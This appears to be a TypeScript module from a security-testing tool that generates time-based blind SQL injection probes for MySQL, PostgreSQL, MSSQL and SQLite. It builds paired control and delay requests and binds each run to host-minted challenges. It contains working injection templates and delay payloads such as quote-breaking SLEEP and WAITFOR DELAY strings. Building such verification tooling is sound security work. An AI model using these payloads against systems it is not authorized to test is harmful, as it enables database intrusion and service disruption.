/**
 * Host-minted timing construct for the `boolean_or_timing` floor recipe (`mode: 'timing'`).
 *
 * The receipt kernel (R3-16 / H-15) only accepts a timing differential when every control and probe
 * arm carries a per-exchange `hostTimingChallenge` stamp, the probe arm carries the host-minted delay
 * token, and the control arm carries the zero-delay control token. The planner therefore records
 * a single value template with a `{{delayToken}}` placeholder. The recipe mints one challenge per run
 * and renders the control arm with the zero-delay token and the probe arm with the delay token. The
 * construct is always host-chosen from a fixed dialect table, never taken from worker-supplied args.
 */
import { defaultHostMintedOracle, exactPathnameOf } from '../../proof-receipt.ts'
import type { HostMintedTimingChallenge, TimingConstructFamily } from '../../proof-receipt.ts'

export type FloorTimingDialect = 'mysql' | 'postgres' | 'sqlite' | 'mssql'

export const FLOOR_TIMING_DIALECTS: readonly FloorTimingDialect[] = ['mysql', 'postgres', 'sqlite', 'mssql']

/** Placeholder the planner leaves in the injected value; the recipe fills it per arm. */
export const FLOOR_DELAY_TOKEN_PLACEHOLDER = '{{delayToken}}'

const ENCODED_PLACEHOLDER_RE = /%7B%7BdelayToken%7D%7D/gi
const HAS_ENCODED_PLACEHOLDER_RE = /%7B%7BdelayToken%7D%7D/i

export function isFloorTimingDialect(value: unknown): value is FloorTimingDialect {
  return typeof value === 'string' && (FLOOR_TIMING_DIALECTS as readonly string[]).includes(value)
}

/**
 * Host-chosen delay / zero-delay construct pair. `undefined` keeps the kernel's default family tokens.
 * `delayMs` must already be the minted (clamped) challenge delay.
 */
export function floorTimingTokens(dialect: FloorTimingDialect | undefined, delayMs: number): { delayToken: string; controlToken: string } | undefined {
  const seconds = Math.max(1, Math.round(delayMs / 1000))
  const fractional = String(Number((delayMs / 1000).toFixed(2)))
  switch (dialect) {
    case 'mysql': return { delayToken: `SLEEP(${fractional})`, controlToken: 'SLEEP(0)' }
    case 'postgres': return { delayToken: `pg_sleep(${fractional})`, controlToken: 'pg_sleep(0)' }
    case 'mssql': return { delayToken: `WAITFOR DELAY '0:0:${seconds}'`, controlToken: `WAITFOR DELAY '0:0:0'` }
    case 'sqlite': return { delayToken: `RANDOMBLOB(${delayMs * 25_000})`, controlToken: 'RANDOMBLOB(0)' }
    default: return undefined
  }
}

/** The single injected-value template both timing arms share (differs only by the rendered token). */
export function floorTimingValueTemplate(baseline: string, dialect: FloorTimingDialect): string {
  const t = FLOOR_DELAY_TOKEN_PLACEHOLDER
  switch (dialect) {
    case 'mysql': return `${baseline}' AND ${t}-- -`
    case 'postgres': return `${baseline}' AND (SELECT 1 FROM ${t}) IS NULL-- -`
    case 'mssql': return `${baseline}'; ${t}-- -`
    case 'sqlite': return `${baseline}' AND 1=LIKE('ABCDEFG',UPPER(HEX(${t})))-- -`
  }
}

/** Timing construct family implied by the receipt class (SQL unless the class names another family). */
export function floorTimingFamily(receiptClass: string): TimingConstructFamily {
  const lower = receiptClass.trim().toLowerCase()
  if (lower === 'nosqli' || lower === 'nosql_injection') return 'nosqli'
  if (lower === 'cmdi' || lower === 'command_injection') return 'cmdi'
  return 'sqli'
}

/** Render one string, filling both the raw and the URL-encoded placeholder forms. */
export function renderFloorTimingString(value: string, token: string): string {
  return value.replaceAll(FLOOR_DELAY_TOKEN_PLACEHOLDER, token).replace(ENCODED_PLACEHOLDER_RE, () => encodeURIComponent(token))
}

/** Deep-render every string leaf of a JSON body / header map. */
export function renderFloorTimingValue<T>(value: T, token: string): T {
  if (typeof value === 'string') return renderFloorTimingString(value, token) as T
  if (Array.isArray(value)) return value.map(item => renderFloorTimingValue(item, token)) as T
  if (value && typeof value === 'object') {
    return Object.fromEntries(Object.entries(value as Record<string, unknown>).map(([k, v]) => [k, renderFloorTimingValue(v, token)])) as T
  }
  return value
}

/** True when any carrier of the recipe arguments still holds the placeholder. */
export function hasFloorTimingPlaceholder(...values: unknown[]): boolean {
  return values.some(value => {
    if (value === undefined || value === null) return false
    const text = typeof value === 'string' ? value : JSON.stringify(value)
    return text.includes(FLOOR_DELAY_TOKEN_PLACEHOLDER) || HAS_ENCODED_PLACEHOLDER_RE.test(text)
  })
}

/** The `boolean_or_timing` argument fields the timing construct reads and renders. */
export interface FloorTimingArgsShape {
  origin: string
  method: string
  pathAndQuery: string
  vulnClass: string
  controlPathAndQuery?: string
  probePathAndQuery?: string
  controlJsonBody?: unknown
  probeJsonBody?: unknown
  controlRequest?: unknown
  probeRequest?: unknown
  receiptClass?: string
  timingDialect?: FloorTimingDialect
  delayMs?: number
}

export interface FloorTimingArms<A> {
  challenge: HostMintedTimingChallenge
  param: string | null
  /** Arguments rendered with the zero-delay control token / the host-minted delay token. */
  control: A
  probe: A
  /** Per-exchange arm stamp bound to this run, route, param, and exchange. */
  stamp(arm: 'control' | 'probe', exchangeId: string, pathAndQuery: string): HostMintedTimingChallenge
}

/**
 * Mint one host timing challenge for a recipe run and render both arms from the shared template.
 * Returns null when no carrier holds the placeholder (the arms could not carry a host construct).
 */
export function mintFloorTimingArms<A extends FloorTimingArgsShape>(
  args: A,
  runId: string,
  paramOf: (controlPath: string, probePath: string) => string | null | undefined,
): FloorTimingArms<A> | null {
  const carriers = [args.pathAndQuery, args.controlPathAndQuery, args.probePathAndQuery, args.controlJsonBody, args.probeJsonBody, args.controlRequest, args.probeRequest]
  if (!hasFloorTimingPlaceholder(...carriers)) return null
  const controlPathOf = (a: A) => a.controlPathAndQuery ?? a.pathAndQuery
  const probePathOf = (a: A) => a.probePathAndQuery ?? a.pathAndQuery
  // Both arms share one template, so the injected parameter is wherever distinct sentinels land.
  const param = paramOf(controlPathOf(renderFloorTimingValue(args, 'kovo0')), probePathOf(renderFloorTimingValue(args, 'kovo1'))) ?? null
  const delayMs = Math.max(1_000, Math.min(Math.round(args.delayMs ?? 2_000), 15_000))
  const challenge = defaultHostMintedOracle.mintTimingChallenge(
    floorTimingFamily(args.receiptClass ?? args.vulnClass),
    delayMs,
    floorTimingTokens(args.timingDialect, delayMs),
    { runId, origin: args.origin, method: args.method, route: exactPathnameOf(controlPathOf(args)), param },
  )
  return {
    challenge,
    param,
    control: renderFloorTimingValue(args, challenge.controlToken),
    probe: renderFloorTimingValue(args, challenge.delayToken),
    stamp: (arm, exchangeId, pathAndQuery) => defaultHostMintedOracle.stampTimingChallengeArm(challenge, arm, {
      origin: args.origin, method: args.method, route: exactPathnameOf(pathAndQuery), param, exchangeId,
    }),
  }
}
